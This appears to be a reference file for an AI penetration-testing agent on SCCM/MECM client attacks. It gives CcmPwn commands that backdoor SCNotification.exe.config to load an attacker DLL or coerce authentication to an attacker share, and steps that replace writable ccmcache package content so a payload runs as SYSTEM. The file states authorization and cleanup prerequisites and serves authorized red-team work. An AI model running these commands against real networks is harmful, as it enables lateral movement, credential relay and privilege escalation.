# SCCM/MECM — Client-Side Elevation & Persistence

Prerequisite for everything here: confirm authorization
and a defined blast-radius boundary, and register the fixture (`record_fixture`) before acting,
close it with `record_cleanup`. Scope and sign-off: `skill_load('sccm-methodology')`.

### CcmExec Session-Hijack Persistence

`CcmExec` (native SCCM client service, every interactive session) can be hijacked for lateral
movement/persistence with local admin via [CcmPwn](https://github.com/mandiant/CcmPwn) — backdoor
`SCNotification.exe.config` to load an attacker DLL, or coerce `SCNotification.exe` into loading
from an attacker share:

```bash
python3 ccmpwn.py domain/user:password@workstation.domain.local exec -dll evil.dll -config exploit.config   # CcmPwn: not in the image, operator-provisioned
python3 ccmpwn.py domain/user:password@workstation.domain.local coerce -computer 10.10.10.10
```
COERCE-2 (MCM) is the `coerce` half above: with local admin on an SCCM client,
`ccmpwn.py … coerce` overwrites `C:\Windows\CCM\SCNotification.exe.config` to
point at an assembly on an attacker share and restarts CcmExec; the next
logged-on user's `SCNotification.exe` then authenticates to that share —
capture or relay it. CcmPwn restores the original config itself; verify the
file afterwards.

### Writable client cache (`ccmcache`) package replacement — ELEVATE-6

Prereq: SCCM client installed on the host and its cache directory
(`C:\Windows\ccmcache`, `C:\ccmcache`, or a custom path) writable or renameable
by a non-admin — check with `icacls <cachepath>` (`BUILTIN\Users:(OI)(CI)(M)` =
vulnerable) — plus a package/application available in Software Center. The
client runs Software Center installs as SYSTEM via CcmExec, so replaced cached
content executes as `NT AUTHORITY\SYSTEM` on reinstall:

```powershell
# on an owned foothold as the low-privileged user: back up the original
# package content first (record_cleanup), then replace it and trigger reinstall
Copy-Item C:\Windows\ccmcache\<pkg>\ C:\Temp\pkg-backup\ -Recurse
# overwrite the cached installer/script with the payload, then reinstall the
# package from Software Center (or force a software-evaluation cycle)
```

Proof: the payload runs as SYSTEM (`whoami` inside it). Cleanup: restore the
original cached files from the backup and verify hash equality, confirm the
package reinstalls clean. Local `state-change` on an owned host only.

### Exposed HTTP Surface

Treat any reachable MP/DP/AdminService HTTP(S) endpoint as standard web attack surface (the `web-*`
skills) — check outstanding patches before assuming only the documented abuse paths apply.

Companion references: `skill_ref('sccm-methodology', 'sccm-overview')`,
`skill_ref('sccm-methodology', 'sccm-recon-creds')`, `skill_ref('sccm-methodology', 'sccm-takeover-elevate')`.
